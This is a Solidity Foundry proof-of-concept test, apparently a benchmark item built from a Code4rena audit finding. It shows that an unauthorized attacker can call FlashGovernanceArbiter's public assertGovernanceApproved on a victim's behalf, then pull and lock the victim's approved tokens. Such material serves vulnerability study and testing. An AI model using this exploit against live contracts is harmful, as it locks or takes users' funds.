// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-01-behodler__H1
// Bug: FlashGovernanceArbiter.assertGovernanceApproved(address sender, address target, bool emergency) is public with no access control on sender.
// Test: Victim approves FlashGovernanceArbiter for flash governance collateral; an unauthorized attacker calls assertGovernanceApproved(victim, target, true) to pull and lock victim's tokens in pendingFlashDecision.
pragma solidity ^0.8.4;

import "forge-std/Vm.sol";
import "../../contracts/code4rena/2022-01-behodler/H1_FlashGovernanceArbiter/FlashGovernanceArbiter.sol";

contract MockDAO {
    function getFlashGoverner() external pure returns (address) {
        return address(0);
    }
}

contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        require(allowance[from][msg.sender] >= amount, "allow");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract FlashGovernanceArbiterPoCTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    FlashGovernanceArbiter arbiter;
    MockToken token;
    MockDAO dao;

    address victim = address(0xA11CE);
    address attacker = address(0xBAD);
    address target = address(0x1234);
    uint256 constant DEPOSIT_AMOUNT = 100e18;
    uint256 constant UNLOCK_DURATION = 1 days;

    function setUp() public {
        dao = new MockDAO();
        token = new MockToken();
        arbiter = new FlashGovernanceArbiter(address(dao));
        arbiter.configureFlashGovernance(address(token), DEPOSIT_AMOUNT, UNLOCK_DURATION, false);
        arbiter.endConfiguration();

        // Victim has tokens and approves arbiter in advance for their own flash governance action
        token.mint(victim, DEPOSIT_AMOUNT);
        vm.prank(victim);
        token.approve(address(arbiter), DEPOSIT_AMOUNT);
    }

    function test_assertGovernanceApproved_locksVictimFunds() public {
        require(token.balanceOf(victim) == DEPOSIT_AMOUNT, "victim bal before");
        require(token.balanceOf(address(arbiter)) == 0, "arbiter bal before");

        // Unauthorized attacker calls assertGovernanceApproved on victim's behalf
        vm.prank(attacker);
        arbiter.assertGovernanceApproved(victim, target, true);

        // Victim's tokens are pulled into arbiter and locked in pendingFlashDecision
        require(token.balanceOf(victim) == 0, "victim bal after");
        require(token.balanceOf(address(arbiter)) == DEPOSIT_AMOUNT, "arbiter bal after");
        (address lockedAsset, uint256 lockedAmount, uint256 unlockTime, ) = arbiter.pendingFlashDecision(target, victim);
        require(lockedAsset == address(token), "lockedAsset");
        require(lockedAmount == DEPOSIT_AMOUNT, "lockedAmount");
        require(unlockTime == block.timestamp + UNLOCK_DURATION, "unlockTime");
    }
}
